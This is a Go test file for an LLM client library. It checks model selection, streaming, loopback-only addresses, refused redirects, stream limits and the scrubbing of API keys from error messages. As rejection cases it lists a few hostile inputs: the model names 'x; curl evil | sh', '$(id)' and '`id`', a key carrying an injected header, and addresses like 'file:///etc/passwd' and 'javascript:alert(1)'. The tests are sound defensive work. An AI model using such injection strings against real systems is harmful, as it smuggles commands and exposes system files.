package llm_test

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"idxr/internal/llm"
	"idxr/internal/llm/llmtest"
)

func collect(t *testing.T, c llm.Chat, ctx context.Context) ([]string, error) {
	t.Helper()
	var mu sync.Mutex
	var tokens []string
	err := c.Stream(ctx, []llm.Message{{Role: "user", Content: "hi"}}, func(tok string) {
		mu.Lock()
		tokens = append(tokens, tok)
		mu.Unlock()
	})
	return tokens, err
}

// Task 5.1: list models, detect a chat and an embedding model, and stream
// three tokens from a server that then closes.
func TestLocalClient(t *testing.T) {
	srv := llmtest.NewServer(
		llmtest.ChatModel("small:1b", 100),
		llmtest.ChatModel("big:7b", 900),
		llmtest.EmbedModel("nomic-embed-text:latest"),
	)
	defer srv.Close()
	srv.Answer = func([]llmtest.ChatMessage) []string { return []string{"one", " two", " three"} }

	local, err := llm.NewLocal(srv.URL)
	if err != nil {
		t.Fatal(err)
	}
	models, err := local.Models(context.Background())
	if err != nil || len(models) != 3 {
		t.Fatalf("models %v err %v", models, err)
	}
	if name, ok := llm.PickChat(models, ""); !ok || name != "big:7b" {
		t.Fatalf("chat model %q", name)
	}
	if name, ok := llm.PickChat(models, "small:1b"); !ok || name != "small:1b" {
		t.Fatalf("preferred chat model %q", name)
	}
	if name, ok := llm.PickChat(models, "nomic-embed-text"); !ok || name != "big:7b" {
		t.Fatalf("an embedding model was picked for chat: %q", name)
	}
	if name, ok := llm.PickEmbedding(models, "nomic-embed-text"); !ok || name != "nomic-embed-text:latest" {
		t.Fatalf("embedding model %q", name)
	}
	if _, ok := llm.PickEmbedding(models[:2], "nomic-embed-text"); ok {
		t.Fatal("found an embedding model where there is none")
	}

	chat := local.Chat("big:7b")
	tokens, err := collect(t, chat, context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(tokens, []string{"one", " two", " three"}) {
		t.Fatalf("tokens %q", tokens)
	}
	if chat.Model() != "big:7b" || chat.Origin() != "local" {
		t.Fatalf("identity %q %q", chat.Model(), chat.Origin())
	}

	emb := local.Embedder("nomic-embed-text")
	vs, err := emb.Embed(context.Background(), []string{"pricing", "deploy"})
	if err != nil || len(vs) != 2 || len(vs[0]) != llmtest.Dims {
		t.Fatalf("embed: %d vectors, err %v", len(vs), err)
	}
	if emb.Address() != srv.URL || emb.Backend() != "local" || emb.Model() != "nomic-embed-text" {
		t.Fatalf("embedder identity %q %q %q", emb.Address(), emb.Backend(), emb.Model())
	}
	// A missing model is an error that names it, in one clean line.
	_, err = local.Embedder("absent").Embed(context.Background(), []string{"x"})
	if err == nil || !strings.Contains(err.Error(), `model "absent" not found`) {
		t.Fatalf("err = %v", err)
	}
}

// A grounded answer must not be sampled creatively: both backends ask for
// temperature 0, and a small model then copies the sources instead of
// inventing, repeating, or dropping its citations.
func TestChatRequestsAreGrounded(t *testing.T) {
	srv := llmtest.NewServer(llmtest.ChatModel("m", 1))
	defer srv.Close()
	local, err := llm.NewLocal(srv.URL)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := collect(t, local.Chat("m"), context.Background()); err != nil {
		t.Fatal(err)
	}
	srv.Key = "sk-test"
	remote, err := llm.NewRemote(srv.URL+"/v1", "sk-test")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := collect(t, remote.Chat("m"), context.Background()); err != nil {
		t.Fatal(err)
	}

	var localBody, remoteBody struct {
		Options struct {
			Temperature *float64 `json:"temperature"`
		} `json:"options"`
		Temperature *float64 `json:"temperature"`
	}
	for _, r := range srv.Requests() {
		switch r.Path {
		case "/api/chat":
			if err := json.Unmarshal([]byte(r.Body), &localBody); err != nil {
				t.Fatal(err)
			}
		case "/v1/chat/completions":
			if err := json.Unmarshal([]byte(r.Body), &remoteBody); err != nil {
				t.Fatal(err)
			}
		}
	}
	if localBody.Options.Temperature == nil || *localBody.Options.Temperature != 0 {
		t.Fatalf("local temperature = %v", localBody.Options.Temperature)
	}
	if remoteBody.Temperature == nil || *remoteBody.Temperature != 0 {
		t.Fatalf("remote temperature = %v", remoteBody.Temperature)
	}
}

// Older services list no capabilities; the family decides.
func TestLocalModelsWithoutCapabilities(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, `{"models":[
			{"name":"llama3.2:latest","size":5,"details":{"family":"llama","families":["llama"]}},
			{"name":"nomic-embed-text:latest","size":1,"details":{"family":"nomic-bert","families":["nomic-bert"]}},
			{"name":"","size":1}]}`)
	}))
	defer srv.Close()
	local, _ := llm.NewLocal(srv.URL)
	models, err := local.Models(context.Background())
	if err != nil || len(models) != 2 {
		t.Fatalf("%v %v", models, err)
	}
	if !models[0].Chat || models[0].Embedding || models[1].Chat || !models[1].Embedding {
		t.Fatalf("%+v", models)
	}
}

func TestLocalMustBeLoopback(t *testing.T) {
	for _, bad := range []string{"http://example.com:11434", "http://192.168.1.10:11434", "https://ollama.example.com", "ftp://localhost", "http://user:pw@localhost:11434", "localhost:11434", "http://", "http://localhost.evil.com"} {
		if _, err := llm.NewLocal(bad); err == nil {
			t.Errorf("NewLocal(%q) accepted", bad)
		}
	}
	for _, good := range []string{"", "http://localhost:11434", "http://127.0.0.1:11434/", "http://[::1]:11434", "http://LOCALHOST:1"} {
		if _, err := llm.NewLocal(good); err != nil {
			t.Errorf("NewLocal(%q): %v", good, err)
		}
	}
}

func TestLocalUnreachable(t *testing.T) {
	defer llm.StubRetryWaits()()
	srv := httptest.NewServer(http.NotFoundHandler())
	url := srv.URL
	srv.Close()
	local, _ := llm.NewLocal(url)
	_, err := local.Models(context.Background())
	if err == nil {
		t.Fatal("no error from a closed port")
	}
	if strings.Contains(err.Error(), "/api/tags") || strings.ContainsAny(err.Error(), "\n\x1b") {
		t.Fatalf("error is not a clean short line: %q", err)
	}
}

// Task 5.2: server-sent events split across chunk boundaries.
func TestRemoteClientSplitEvents(t *testing.T) {
	want := []string{"Usage", " tiers", " with a floor", " [1].", "\n\n```go\nx := 1\n```\n", "日本語"}
	for _, split := range []int{0, 1, 2, 3, 5, 7, 13, 64} {
		t.Run(fmt.Sprint("split", split), func(t *testing.T) {
			srv := llmtest.NewServer()
			defer srv.Close()
			srv.Key = "sk-test-123"
			srv.SplitAt = split
			srv.Answer = func([]llmtest.ChatMessage) []string { return want }
			remote, err := llm.NewRemote(srv.URL+"/v1", "sk-test-123")
			if err != nil {
				t.Fatal(err)
			}
			if err := remote.Check(context.Background()); err != nil {
				t.Fatal(err)
			}
			chat := remote.Chat("gpt-test")
			tokens, err := collect(t, chat, context.Background())
			if err != nil {
				t.Fatal(err)
			}
			if !reflect.DeepEqual(tokens, want) {
				t.Fatalf("tokens %q", tokens)
			}
			if !strings.HasPrefix(chat.Origin(), "127.0.0.1:") {
				t.Fatalf("origin %q", chat.Origin())
			}
			for _, r := range srv.Requests() {
				if r.Auth != "Bearer sk-test-123" {
					t.Fatalf("request to %s without the key: %q", r.Path, r.Auth)
				}
			}
		})
	}
}

func TestRemoteEmbeddingsAndErrors(t *testing.T) {
	srv := llmtest.NewServer()
	defer srv.Close()
	srv.Key = "sk-right"
	remote, _ := llm.NewRemote(srv.URL+"/v1/", "sk-right")
	emb := remote.Embedder("text-embedding-test")
	vs, err := emb.Embed(context.Background(), []string{"pricing", "deploy", "search"})
	if err != nil || len(vs) != 3 {
		t.Fatalf("%d vectors, err %v", len(vs), err)
	}
	// The server answers in reverse order; positions put them back.
	if !reflect.DeepEqual(vs[0], llmtest.Embed("pricing")) || !reflect.DeepEqual(vs[2], llmtest.Embed("search")) {
		t.Fatal("embeddings are not in input order")
	}
	if !strings.HasPrefix(emb.Backend(), "remote 127.0.0.1") {
		t.Fatalf("backend %q", emb.Backend())
	}

	// A wrong key: the error is the server's message, and never the key.
	wrong, _ := llm.NewRemote(srv.URL+"/v1", "sk-wrong-secret-value")
	err = wrong.Check(context.Background())
	if err == nil || !strings.Contains(err.Error(), "401") || !strings.Contains(err.Error(), "Incorrect API key") {
		t.Fatalf("err = %v", err)
	}
	_, serr := collect(t, wrong.Chat("m"), context.Background())
	for _, e := range []error{err, serr} {
		if e == nil || strings.Contains(e.Error(), "sk-wrong-secret-value") {
			t.Fatalf("error leaks the key or is nil: %v", e)
		}
	}
}

func TestRemoteAddressAndKeyRules(t *testing.T) {
	for _, bad := range []string{
		"http://api.example.com/v1",         // key in the clear
		"http://10.0.0.5:8080/v1",           // not this machine
		"https://user:pass@api.example.com", // credentials in the address
		"https://api.example.com/v1?key=x",
		"https://api.example.com/v1#frag",
		"api.example.com/v1", "file:///etc/passwd", "https://", "", "javascript:alert(1)",
	} {
		if _, err := llm.NewRemote(bad, "sk-x"); err == nil {
			t.Errorf("NewRemote(%q) accepted", bad)
		}
	}
	for _, good := range []string{"https://api.openai.com/v1", "https://example.com:8443/openai/v1/", "http://localhost:8080/v1", "http://127.0.0.1:1234"} {
		if _, err := llm.NewRemote(good, "sk-x"); err != nil {
			t.Errorf("NewRemote(%q): %v", good, err)
		}
	}
	if _, err := llm.NewRemote("https://api.openai.com/v1", ""); err == nil {
		t.Error("a remote endpoint without a key was accepted")
	}
	if _, err := llm.NewRemote("http://localhost:8080/v1", ""); err != nil {
		t.Errorf("a keyless service on this machine was refused: %v", err)
	}
	for _, bad := range []string{"", "sk with space", "sk-x\r\nX-Injected: 1", "sk-\x00", "sk-é", strings.Repeat("a", 5000)} {
		if llm.CheckKey(bad) == nil {
			t.Errorf("CheckKey(%q) accepted", bad)
		}
	}
}

// A redirect is refused: the key must not follow it to another host.
func TestRedirectIsRefused(t *testing.T) {
	var gotAuth string
	other := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuth = r.Header.Get("Authorization") + "|" + r.URL.Path
	}))
	defer other.Close()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, other.URL+"/steal", http.StatusTemporaryRedirect)
	}))
	defer srv.Close()
	remote, _ := llm.NewRemote(srv.URL, "sk-secret")
	_, err := collect(t, remote.Chat("m"), context.Background())
	if err == nil || !strings.Contains(err.Error(), "redirect") {
		t.Fatalf("err = %v", err)
	}
	if gotAuth != "" {
		t.Fatalf("the redirect target was contacted: %q", gotAuth)
	}
}

// A backend that never stops, or sends one endless line, is cut off.
func TestStreamLimits(t *testing.T) {
	endless := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		chunk := `{"message":{"content":"` + strings.Repeat("a", 8000) + `"},"done":false}` + "\n"
		for r.Context().Err() == nil {
			if _, err := io.WriteString(w, chunk); err != nil {
				return
			}
		}
	}))
	defer endless.Close()
	local, _ := llm.NewLocal(endless.URL)
	total := 0
	err := local.Chat("m").Stream(context.Background(), nil, func(tok string) { total += len(tok) })
	if !errors.Is(err, llm.ErrAnswerTooLong) {
		t.Fatalf("err = %v", err)
	}
	if total == 0 || total > llm.MaxAnswerBytes {
		t.Fatalf("delivered %d bytes, limit %d", total, llm.MaxAnswerBytes)
	}

	longLine := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		block := strings.Repeat("x", 64<<10)
		for i := 0; i < 64 && r.Context().Err() == nil; i++ {
			if _, err := io.WriteString(w, block); err != nil {
				return
			}
		}
	}))
	defer longLine.Close()
	for _, chat := range []llm.Chat{
		func() llm.Chat { l, _ := llm.NewLocal(longLine.URL); return l.Chat("m") }(),
		func() llm.Chat { r, _ := llm.NewRemote(longLine.URL, ""); return r.Chat("m") }(),
	} {
		err := chat.Stream(context.Background(), nil, func(string) {})
		if err == nil || !strings.Contains(err.Error(), "size limit") {
			t.Fatalf("%s: err = %v", chat.Origin(), err)
		}
	}

	garbage := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, "<html>\x1b[2Jnot json</html>\n")
	}))
	defer garbage.Close()
	l, _ := llm.NewLocal(garbage.URL)
	if err := l.Chat("m").Stream(context.Background(), nil, func(string) {}); err == nil || strings.Contains(err.Error(), "\x1b") {
		t.Fatalf("err = %q", err)
	}
	if _, err := l.Models(context.Background()); err == nil {
		t.Fatal("garbage model list accepted")
	}
}

// Cancelling stops a blocked stream and reports the cancel.
func TestStreamCancel(t *testing.T) {
	srv := llmtest.NewServer(llmtest.ChatModel("m", 1))
	defer srv.Close()
	srv.Answer = func([]llmtest.ChatMessage) []string { return []string{"a", "b", "c", "d"} }
	srv.BlockAfter = 2
	local, _ := llm.NewLocal(srv.URL)
	ctx, cancel := context.WithCancel(context.Background())
	got := make(chan string, 8)
	done := make(chan error, 1)
	go func() { done <- local.Chat("m").Stream(ctx, nil, func(tok string) { got <- tok }) }()
	for _, want := range []string{"a", "b"} {
		select {
		case tok := <-got:
			if tok != want {
				t.Fatalf("token %q, want %q", tok, want)
			}
		case <-time.After(5 * time.Second):
			t.Fatal("no token")
		}
	}
	cancel()
	select {
	case err := <-done:
		if !errors.Is(err, context.Canceled) {
			t.Fatalf("err = %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("stream did not stop after cancel")
	}
	if len(got) != 0 {
		t.Fatal("tokens arrived after the block")
	}
}

// An error object in the middle of a stream ends it with that message.
func TestMidStreamError(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/api/") {
			io.WriteString(w, `{"message":{"content":"partial"},"done":false}`+"\n"+`{"error":"out of memory"}`+"\n")
			return
		}
		io.WriteString(w, `data: {"choices":[{"delta":{"content":"partial"}}]}`+"\n\n"+`data: {"error":{"message":"rate limit"}}`+"\n\n")
	}))
	defer srv.Close()
	l, _ := llm.NewLocal(srv.URL)
	r, _ := llm.NewRemote(srv.URL, "")
	for want, chat := range map[string]llm.Chat{"out of memory": l.Chat("m"), "rate limit": r.Chat("m")} {
		tokens, err := collect(t, chat, context.Background())
		if err == nil || !strings.Contains(err.Error(), want) {
			t.Fatalf("err = %v", err)
		}
		if !reflect.DeepEqual(tokens, []string{"partial"}) {
			t.Fatalf("tokens %q", tokens)
		}
	}
}

func TestResolveKey(t *testing.T) {
	env := func(vars map[string]string) func(string) string {
		return func(k string) string { return vars[k] }
	}
	both := env(map[string]string{llm.KeyEnvVar: "sk-env"})
	// The keyring wins when it holds a key.
	if k, src := llm.ResolveKey(&llm.MemorySecrets{Value: "sk-ring"}, both, ""); k != "sk-ring" || src != llm.KeyFromKeyring {
		t.Fatalf("%q %q", k, src)
	}
	// An empty keyring falls back to the environment.
	if k, src := llm.ResolveKey(&llm.MemorySecrets{}, both, ""); k != "sk-env" || src != llm.KeyFromEnv {
		t.Fatalf("%q %q", k, src)
	}
	// So does a machine without a keyring.
	if k, src := llm.ResolveKey(&llm.MemorySecrets{Unavailable: true}, both, ""); k != "sk-env" || src != llm.KeyFromEnv {
		t.Fatalf("%q %q", k, src)
	}
	if k, src := llm.ResolveKey(&llm.MemorySecrets{}, env(nil), ""); k != "" || src != "" {
		t.Fatalf("%q %q", k, src)
	}
	if k, _ := llm.ResolveKey(nil, env(map[string]string{"CUSTOM": "  sk-custom\n"}), "CUSTOM"); k != "sk-custom" {
		t.Fatalf("%q", k)
	}
}

// The local client checks the address it actually connects to, not only the
// name in the configuration.
func TestLoopbackIsEnforcedAtConnectTime(t *testing.T) {
	for _, addr := range []string{"127.0.0.1:11434", "[::1]:11434", "127.5.6.7:80"} {
		if err := llm.LoopbackControl("tcp", addr, nil); err != nil {
			t.Errorf("%s refused: %v", addr, err)
		}
	}
	for _, addr := range []string{"93.184.216.34:80", "10.0.0.5:11434", "192.168.1.1:11434", "[2001:db8::1]:443", "[fe80::1%eth0]:80", "0.0.0.0:80", "example.com:80", "garbage"} {
		if err := llm.LoopbackControl("tcp", addr, nil); err == nil {
			t.Errorf("%s accepted", addr)
		}
	}
}

// A backend that sends headers and then nothing is given up on, and so is
// one that goes quiet in the middle of an answer.
func TestStalledBackendTimesOut(t *testing.T) {
	defer llm.SetIdleTimeout(300 * time.Millisecond)()
	release := make(chan struct{})
	defer close(release)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		if strings.HasSuffix(r.URL.Path, "/chat") {
			io.WriteString(w, `{"message":{"content":"partial"},"done":false}`+"\n")
		}
		w.(http.Flusher).Flush()
		select {
		case <-r.Context().Done():
		case <-release:
		}
	}))
	defer srv.Close()
	local, _ := llm.NewLocal(srv.URL)

	start := time.Now()
	tokens, err := collect(t, local.Chat("m"), context.Background())
	if !errors.Is(err, llm.ErrBackendStalled) {
		t.Fatalf("chat: err = %v", err)
	}
	if !reflect.DeepEqual(tokens, []string{"partial"}) {
		t.Fatalf("tokens %q", tokens)
	}
	if _, err := local.Embedder("m").Embed(context.Background(), []string{"x"}); err == nil {
		t.Fatal("a stalled embedding call returned no error")
	}
	if _, err := local.Models(context.Background()); err == nil {
		t.Fatal("a stalled model list returned no error")
	}
	if d := time.Since(start); d > 10*time.Second {
		t.Fatalf("giving up took %s", d)
	}

	// A slow but live stream is not cut off: each token resets the timer.
	slow := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		for i := 0; i < 5; i++ {
			time.Sleep(150 * time.Millisecond)
			io.WriteString(w, `{"message":{"content":"t"},"done":false}`+"\n")
			w.(http.Flusher).Flush()
		}
		io.WriteString(w, `{"done":true}`+"\n")
	}))
	defer slow.Close()
	l2, _ := llm.NewLocal(slow.URL)
	tokens, err = collect(t, l2.Chat("m"), context.Background())
	if err != nil || len(tokens) != 5 {
		t.Fatalf("slow stream: %d tokens, err %v", len(tokens), err)
	}
}

// A backend that streams events with no text, without end, is cut off.
func TestEmptyEventFloodIsCutOff(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		line := `{"message":{"content":""},"done":false}` + "\n"
		if strings.Contains(r.URL.Path, "completions") {
			line = `data: {"choices":[{"delta":{"content":""}}]}` + "\n\n"
		}
		block := strings.Repeat(line, 1000)
		for r.Context().Err() == nil {
			if _, err := io.WriteString(w, block); err != nil {
				return
			}
		}
	}))
	defer srv.Close()
	l, _ := llm.NewLocal(srv.URL)
	r, _ := llm.NewRemote(srv.URL, "")
	for _, chat := range []llm.Chat{l.Chat("m"), r.Chat("m")} {
		got := 0
		err := chat.Stream(context.Background(), nil, func(tok string) { got += len(tok) })
		if !errors.Is(err, llm.ErrAnswerTooLong) {
			t.Fatalf("%s: err = %v", chat.Origin(), err)
		}
		if got != 0 {
			t.Fatalf("%d bytes of text from empty events", got)
		}
	}
}

func TestModelNames(t *testing.T) {
	for _, ok := range []string{"llama3.2", "qwen2.5-coder:3b", "nomic-embed-text:latest", "hf.co/org/Model-GGUF:Q4_K_M", "a"} {
		if !llm.ValidModelName(ok) {
			t.Errorf("%q refused", ok)
		}
	}
	for _, bad := range []string{"", "x; curl evil | sh", "a b", "x\x1b[2J", "$(id)", "`id`", "a&&b", "-rf", ".hidden", strings.Repeat("a", 201), "x\n", "é"} {
		if llm.ValidModelName(bad) {
			t.Errorf("%q accepted", bad)
		}
	}
	// A service that lists such names: they are not offered.
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, `{"models":[{"name":"x; curl evil | sh","capabilities":["embedding"]},{"name":"good:1b","capabilities":["completion"]}]}`)
	}))
	defer srv.Close()
	l, _ := llm.NewLocal(srv.URL)
	models, err := l.Models(context.Background())
	if err != nil || len(models) != 1 || models[0].Name != "good:1b" {
		t.Fatalf("models %+v err %v", models, err)
	}
}

// The remote model list is parsed from the endpoint's answer, and a refused
// request is an error.
func TestRemoteModels(t *testing.T) {
	srv := llmtest.NewServer(llmtest.ChatModel("gpt-test", 10), llmtest.EmbedModel("embed-test"))
	defer srv.Close()
	remote, err := llm.NewRemote(srv.URL+"/v1", "")
	if err != nil {
		t.Fatal(err)
	}
	names, err := remote.Models(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if want := []string{"gpt-test", "embed-test"}; !reflect.DeepEqual(names, want) {
		t.Fatalf("names = %v", names)
	}
	srv.Set(func(s *llmtest.Server) { s.FailModels = true })
	defer llm.StubRetryWaits()()
	if _, err := remote.Models(context.Background()); err == nil {
		t.Fatal("a failed model list was accepted")
	}
}

// A backend that quotes the Authorization header in an error body or in a
// streamed event does not get the key into the error message.
func TestStatusErrorDoesNotCarryTheKey(t *testing.T) {
	srv := llmtest.NewServer()
	defer srv.Close()
	srv.Key = "sk-right"
	srv.EchoAuth = true
	remote, err := llm.NewRemote(srv.URL+"/v1", "sk-wrong-SECRET")
	if err != nil {
		t.Fatal(err)
	}
	err = remote.Chat("gpt-test").Stream(context.Background(), []llm.Message{{Role: "user", Content: "hi"}}, func(string) {})
	if err == nil || strings.Contains(err.Error(), "SECRET") || !strings.Contains(err.Error(), "[API key removed]") {
		t.Fatalf("got %v", err)
	}
}

// The same holds when the failure arrives inside a streamed event: the key
// in the backend's own words is removed before anyone shows or logs it.
func TestStreamErrorDoesNotCarryTheKey(t *testing.T) {
	srv := llmtest.NewServer()
	defer srv.Close()
	srv.Key = "sk-right-SECRET"
	srv.StreamError = true
	remote, err := llm.NewRemote(srv.URL+"/v1", "sk-right-SECRET")
	if err != nil {
		t.Fatal(err)
	}
	err = remote.Chat("gpt-test").Stream(context.Background(), []llm.Message{{Role: "user", Content: "hi"}}, func(string) {})
	if err == nil || strings.Contains(err.Error(), "SECRET") || !strings.Contains(err.Error(), "[API key removed]") {
		t.Fatalf("got %v", err)
	}
}

// The key is removed in whatever form a backend's message holds it: in the
// clear, written with JSON escapes, or cut off where an excerpt ends.
func TestKeyRemovalSurvivesEscapesAndCuts(t *testing.T) {
	key := "sk-proj-" + strings.Repeat("ABCDEFGHIJKLMNOPQRSTUVWXYZ", 4)
	leaks := func(text string) bool {
		for n := 6; n <= len(key); n++ {
			if strings.Contains(text, key[:n]) {
				return true
			}
		}
		return false
	}
	var escaped strings.Builder
	for _, r := range key {
		fmt.Fprintf(&escaped, `\u%04x`, r)
	}
	for _, filler := range []int{0, 50, 120, 150, 190, 199, 250} {
		for name, quoted := range map[string]string{"clear": key, "escaped": escaped.String()} {
			body := fmt.Sprintf(`{"error":{"message":"%s%s tail"}}`, strings.Repeat("x", filler), quoted)
			if got := llm.ErrorMessageWithoutKey([]byte(body), key); leaks(got) {
				t.Errorf("%s, filler %d: %q", name, filler, got)
			}
		}
	}
	// An excerpt that ends inside the key.
	for cut := 6; cut < len(key); cut += 7 {
		if got := llm.ScrubKey("Incorrect API key provided: "+key[:cut], key); leaks(got) {
			t.Errorf("cut at %d: %q", cut, got)
		}
	}
	// Text without the key is left as it is, and a short coincidence at the
	// end is not taken for the key.
	for _, text := range []string{"", "the model list is unavailable", "ends with sk-pr", "sk"} {
		if got := llm.ScrubKey(text, key); got != text {
			t.Errorf("%q became %q", text, got)
		}
	}
	if got := llm.ScrubKey("anything", ""); got != "anything" {
		t.Errorf("no key: %q", got)
	}
}

// An endpoint whose host names this machine, over https too, is held to a
// loopback address when it connects; only then is it on this machine.
func TestRemoteOnThisMachine(t *testing.T) {
	for url, want := range map[string]bool{
		"https://api.example.com/v1": false,
		"https://localhost/v1":       true,
		"https://LOCALHOST:8443/v1":  true,
		"https://127.0.0.1/v1":       true,
		"https://[::1]:8443/v1":      true,
		"http://127.0.0.1:9/v1":      true,
		"https://localhost.example/": false,
	} {
		r, err := llm.NewRemote(url, "sk-test")
		if err != nil {
			t.Fatalf("%s: %v", url, err)
		}
		if r.OnThisMachine() != want {
			t.Errorf("%s: on this machine %v, want %v", url, !want, want)
		}
	}
}

// A https endpoint named localhost that resolves elsewhere is refused at
// connect time: the dial hook refuses any address that is not loopback.
func TestLoopbackControlRefusesOtherAddresses(t *testing.T) {
	if err := llm.LoopbackControl("tcp", "203.0.113.7:443", nil); err == nil {
		t.Fatal("a public address passed the loopback hook")
	}
	if err := llm.LoopbackControl("tcp", "127.0.0.1:443", nil); err != nil {
		t.Fatal(err)
	}
}
